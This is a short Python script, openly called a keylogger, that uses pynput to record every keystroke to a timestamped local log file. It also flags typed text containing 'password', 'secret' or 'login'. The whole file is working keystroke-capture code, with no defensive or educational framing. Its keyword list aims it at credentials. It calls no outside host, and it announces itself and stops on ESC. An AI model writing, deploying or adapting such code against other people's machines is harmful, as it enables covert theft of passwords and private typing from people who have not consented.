from pynput import keyboard
from datetime import datetime

# ====== CONFIGURATION ======
LOG_FILE = "key_log.txt"
KEYWORDS = ["password", "secret", "login"]

# Buffer of typed characters for keyword detection
typed_chars = ""

# ====== FUNCTIONS ======

def write_log(message):
    """Write message with timestamp to log file."""
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    with open(LOG_FILE, "a") as f:
        f.write(f"{timestamp} - {message}\n")

def on_press(key):
    """Handle key press events."""
    global typed_chars
    try:
        char = key.char if key.char is not None else str(key)
    except AttributeError:
        char = str(key)
    
    write_log(char)
    typed_chars += char

    # Keyword detection
    for word in KEYWORDS:
        if word in typed_chars.lower():
            print(f"[ALERT] Keyword '{word}' detected!")

def on_release(key):
    """Handle key release events."""
    if key == keyboard.Key.esc:  # Press ESC to stop
        print("[INFO] Keylogger stopped.")
        return False

def start_keylogger():
    """Start the keylogger listener."""
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

# ====== MAIN ======
if __name__ == "__main__":
    print("[INFO] Keylogger started. Press ESC to stop.")
    start_keylogger()
